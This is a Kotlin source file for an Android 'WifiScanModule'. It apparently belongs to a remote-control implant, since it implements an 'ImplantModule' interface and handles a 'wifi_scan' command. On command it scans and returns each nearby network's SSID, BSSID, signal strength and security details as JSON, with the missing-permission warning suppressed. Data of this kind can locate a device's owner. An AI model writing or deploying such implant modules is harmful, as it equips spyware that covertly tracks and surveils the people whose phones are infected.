package com.platform.agent.modules

import android.annotation.SuppressLint
import android.content.Context
import android.net.wifi.WifiManager
import android.os.Build
import org.json.JSONArray
import org.json.JSONObject

object WifiScanModule : ImplantModule {
    override val commandName = "wifi_scan"

    @SuppressLint("MissingPermission")
    override fun execute(context: Context, params: JSONObject): JSONObject {
        val wm = context.applicationContext.getSystemService(Context.WIFI_SERVICE) as? WifiManager
            ?: return JSONObject().put("ok", false).put("error", "wifi_manager_unavailable")

        val triggerScan = params.optBoolean("trigger_scan", true)
        var scanStarted = false
        if (triggerScan) {
            scanStarted = try {
                @Suppress("DEPRECATION")
                wm.startScan()
            } catch (_: Exception) {
                false
            }
        }

        val results = try {
            @Suppress("DEPRECATION")
            wm.scanResults.orEmpty()
        } catch (ex: Exception) {
            return JSONObject().put("ok", false).put("error", ex.message ?: "scan_results_denied")
        }

        val arr = JSONArray()
        for (sr in results) {
            val ssid = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                sr.wifiSsid?.toString() ?: ""
            } else {
                @Suppress("DEPRECATION")
                sr.SSID ?: ""
            }
            arr.put(
                JSONObject()
                    .put("ssid", ssid)
                    .put("bssid", sr.BSSID ?: "")
                    .put("rssi_dbm", sr.level)
                    .put("frequency_mhz", sr.frequency)
                    .put("capabilities", sr.capabilities ?: "")
                    .put("channel_width", sr.channelWidth)
            )
        }

        return JSONObject()
            .put("ok", true)
            .put("scan_started", scanStarted)
            .put("count", arr.length())
            .put("networks", arr)
    }
}
